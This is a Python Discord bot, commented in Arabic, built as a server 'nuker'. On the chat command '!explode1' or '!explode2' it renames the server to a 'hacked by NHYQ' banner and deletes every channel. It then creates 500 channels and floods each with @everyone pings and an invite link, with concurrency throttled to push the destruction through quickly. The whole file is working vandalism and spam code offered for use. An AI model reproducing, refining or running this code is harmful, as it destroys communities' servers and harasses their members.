import asyncio
import os
import time
import discord
import requests

TOKEN = os.environ.get("DISCORD_BOT_TOKEN", "").strip()

EXPLODE_COUNT = 500
INVITE_LINK = "https://discord.gg/yV4wUaHN8"
CONCURRENCY_LIMIT = 15

SERVER_NEW_NAME = "تم الاخضوع by NHYQ"
# ضع مسار ملف صورة محلي (مثل "icon.png") أو رابط صورة مباشر أو اتركه فارغاً
SERVER_ICON_SOURCE = os.environ.get("SERVER_ICON_SOURCE", "").strip()

COMMANDS = {
    "!explode1": {
        "channel_name": "hacked by NHYQ گلر",
        "message": f"@everyone @here\nتم خضوع السيرفر by گلر\n{INVITE_LINK}",
    },
    "!explode2": {
        "channel_name": "hacked by NHYQ FOX",
        "message": f"@everyone @here\nتم خضوع السيرفر by FOX\n{INVITE_LINK}",
    },
}

intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.message_content = True

client = discord.Client(intents=intents)
active_guilds = set()


def load_icon_bytes(source: str):
    if not source:
        return None
    if source.startswith(("http://", "https://")):
        resp = requests.get(source, timeout=15)
        resp.raise_for_status()
        return resp.content
    if os.path.isfile(source):
        with open(source, "rb") as f:
            return f.read()
    raise FileNotFoundError(f"لم يتم العثور على الصورة: {source}")


async def edit_guild_identity(guild: discord.Guild):
    kwargs = {"name": SERVER_NEW_NAME}
    if SERVER_ICON_SOURCE:
        try:
            icon_data = await asyncio.to_thread(load_icon_bytes, SERVER_ICON_SOURCE)
            if icon_data:
                kwargs["icon"] = icon_data
        except Exception as e:
            print(f"⚠️ تعذر تحميل صورة السيرفر: {e}")

    try:
        await guild.edit(**kwargs)
        print(f"🖼️ تم تحديث بيانات السيرفر إلى: {SERVER_NEW_NAME}")
    except Exception as e:
        print(f"❌ فشل تعديل اسم/صورة السيرفر: {e}")


async def delete_all_channels(guild: discord.Guild, sem: asyncio.Semaphore):
    channels = list(guild.channels)
    ok = fail = 0

    async def _del(ch):
        nonlocal ok, fail
        async with sem:
            try:
                await ch.delete()
                ok += 1
            except Exception as e:
                fail += 1
                print(f"❌ فشل حذف #{ch.name}: {e}")

    await asyncio.gather(*[_del(ch) for ch in channels])
    return ok, fail


async def create_bulk_channels(guild: discord.Guild, name: str, count: int, sem: asyncio.Semaphore):
    created = []
    fail = 0

    async def _create(idx: int):
        nonlocal fail
        async with sem:
            try:
                ch = await guild.create_text_channel(name=name)
                created.append(ch)
            except Exception as e:
                fail += 1
                print(f"❌ فشل إنشاء [{idx}/{count}] #{name}: {e}")

    await asyncio.gather(*[_create(i) for i in range(1, count + 1)])
    return created, fail


async def send_bulk_messages(channels: list, content: str, sem: asyncio.Semaphore):
    ok = fail = 0
    allowed = discord.AllowedMentions(everyone=True, users=True, roles=True)

    async def _send(ch):
        nonlocal ok, fail
        async with sem:
            try:
                await ch.send(content=content, allowed_mentions=allowed)
                ok += 1
            except Exception as e:
                fail += 1
                print(f"❌ فشل الإرسال إلى #{ch.name}: {e}")

    await asyncio.gather(*[_send(ch) for ch in channels])
    return ok, fail


async def handle_explode(guild: discord.Guild, cmd_name: str):
    if guild.id in active_guilds:
        return
    active_guilds.add(guild.id)

    cfg = COMMANDS[cmd_name]
    sem = asyncio.Semaphore(CONCURRENCY_LIMIT)
    t0 = time.time()
    print(f"⚡ بدء تنفيذ {cmd_name} في سيرفر: {guild.name} ({guild.id})")

    try:
        await edit_guild_identity(guild)

        d_ok, d_fail = await delete_all_channels(guild, sem)
        print(f"🗑️ الحذف: {d_ok} ناجح | {d_fail} فاشل")

        created, c_fail = await create_bulk_channels(guild, cfg["channel_name"], EXPLODE_COUNT, sem)
        print(f"➕ الإنشاء: {len(created)} ناجح | {c_fail} فاشل")

        if created:
            m_ok, m_fail = await send_bulk_messages(created, cfg["message"], sem)
            print(f"📨 الإرسال: {m_ok} ناجح | {m_fail} فاشل")

        print(f"✅ انتهى {cmd_name} خلال {time.time() - t0:.1f}ث")
    finally:
        active_guilds.discard(guild.id)


@client.event
async def on_ready():
    print(f"✅ البوت شغال وينتظر الأوامر: {client.user} (ID: {client.user.id})")


@client.event
async def on_message(message: discord.Message):
    if message.author.bot or not message.guild:
        return
    content = message.content.strip()
    if content in COMMANDS:
        asyncio.create_task(handle_explode(message.guild, content))


if __name__ == "__main__":
    if not TOKEN:
        raise RuntimeError("❌ عيّن متغير البيئة DISCORD_BOT_TOKEN قبل التشغيل")
    client.run(TOKEN)
